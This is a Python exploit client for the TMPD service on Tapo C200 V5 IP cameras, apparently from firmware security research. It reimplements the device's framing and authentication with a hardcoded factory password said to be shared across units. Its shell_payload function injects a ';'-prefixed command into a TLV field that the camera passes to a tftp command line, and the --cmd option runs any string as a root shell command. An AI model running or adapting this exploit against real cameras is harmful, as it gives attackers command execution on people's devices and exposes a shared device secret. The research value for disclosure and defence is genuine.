#!/usr/bin/env python3
"""Tapo C200 V5 TMPD (TCP 20002) client: TMP framing + MacTool (module 2).

TMPD only opens after factory_mode has been enabled, which takes a call to the
camera's local API with the owner's credentials; see step 2 of the README.

Framing (from analysis of 0x44e66c..0x44e884):
  16-byte header + payload. BE16 payload length at +4, BE32 sequence number at
  +8, checksum field at +12. For the computation only, 5a 6b 7c 8d is placed in
  the checksum field; header + payload are summed as BE32 words and the sum is
  compared with the value at +12 (a trailing remainder of 1-3 bytes is not
  included).

MacTool(0x449428, 0x44df18..0x44e024):
  payload = module(1) subtype(1) digest(16) op(BE16) reserved(BE16)
            datalen(BE16) TLV...
  digest = MD5( MD5(factory_passwd) || payload[18:] )
  factory_passwd is at +0x190 of /user_management/root in ds.
"""
import argparse
import hashlib
import socket
import ssl
import struct
import sys

DEFAULT_HOST = "192.168.191.1"
DEFAULT_PORT = 20002
# The factory_passwd shipped in the stock image: the same value on every unit
# seen so far, not derived per device. Override with --secret if a unit differs.
DEFAULT_SECRET = "zMiVw8Kw0oxKXL0"
MAX_TLV_DATA = 0x96


def recvn(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise EOFError("closed after %d bytes" % len(buf))
        buf += chunk
    return buf


def connect(host=DEFAULT_HOST, port=DEFAULT_PORT, timeout=15):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.minimum_version = ssl.TLSVersion.TLSv1
        ctx.set_ciphers("ALL:@SECLEVEL=0")
    except Exception:
        pass
    sock = ctx.wrap_socket(socket.create_connection((host, port), timeout=timeout))
    sock.sendall(b"\x01\x00\x01\x00")
    reply = recvn(sock, 4)
    if reply != b"\x01\x00\x02\x00":
        raise RuntimeError("handshake reply %s" % reply.hex())
    sock.sendall(b"\x01\x00\x02\x00")
    return sock


def tmp_frame(payload, seq=1):
    hdr = bytearray(16)
    hdr[0] = 1
    hdr[2] = 5
    struct.pack_into(">H", hdr, 4, len(payload))
    struct.pack_into(">I", hdr, 8, seq)
    hdr[12:16] = b"\x5a\x6b\x7c\x8d"
    buf = bytes(hdr) + payload
    words = len(buf) // 4
    total = sum(struct.unpack(">%dI" % words, buf[:words * 4])) & 0xFFFFFFFF
    struct.pack_into(">I", hdr, 12, total)
    return bytes(hdr) + payload


def mactool(op, data, secret):
    body = struct.pack(">HHH", op, 0, len(data)) + data
    digest = hashlib.md5(hashlib.md5(secret).digest() + body).digest()
    return bytes([2, 1]) + digest + body


def tlv(kind, value):
    return struct.pack(">HH", kind, len(value)) + value


def shell_payload(command, secret=DEFAULT_SECRET):
    """TLV 0x38 is inserted unescaped into `tftp -g <ip> -r <value>`
    (0x448538..0x448590). A leading ';' makes the rest run as-is in popen's shell."""
    raw = b";" + command.encode() if isinstance(command, str) else b";" + command
    value = raw + b"\x00" * ((4 - len(raw) % 4) % 4)
    data = tlv(0x38, value)
    if len(data) >= MAX_TLV_DATA:
        raise ValueError("command too long: %d/%d bytes" % (len(data), MAX_TLV_DATA))
    return mactool(2, data, secret.encode() if isinstance(secret, str) else secret)


def send(payload, host=DEFAULT_HOST, port=DEFAULT_PORT, timeout=25):
    sock = connect(host, port, timeout)
    try:
        sock.settimeout(timeout)
        sock.sendall(tmp_frame(payload))
        header = recvn(sock, 16)
        size = struct.unpack(">H", header[4:6])[0]
        body = recvn(sock, size) if size else b""
    finally:
        sock.close()
    status = body[21] if len(body) > 21 else None
    return header, body, status


def main():
    ap = argparse.ArgumentParser(description="Tapo C200 V5 TMPD client")
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--secret", default=DEFAULT_SECRET)
    ap.add_argument("--op", type=int, default=1)
    ap.add_argument("--cmd", help="string to run in the shell (injected into TLV 0x38)")
    args = ap.parse_args()

    if args.cmd:
        payload = shell_payload(args.cmd, args.secret)
    else:
        payload = mactool(args.op, b"", args.secret.encode())
    header, body, status = send(payload, args.host, args.port)
    print("hdr   ", header.hex())
    print("body  ", body.hex())
    print("status", status, "(0=success, 1=unknown TLV, 2=authentication failure)")
    return 0 if status == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
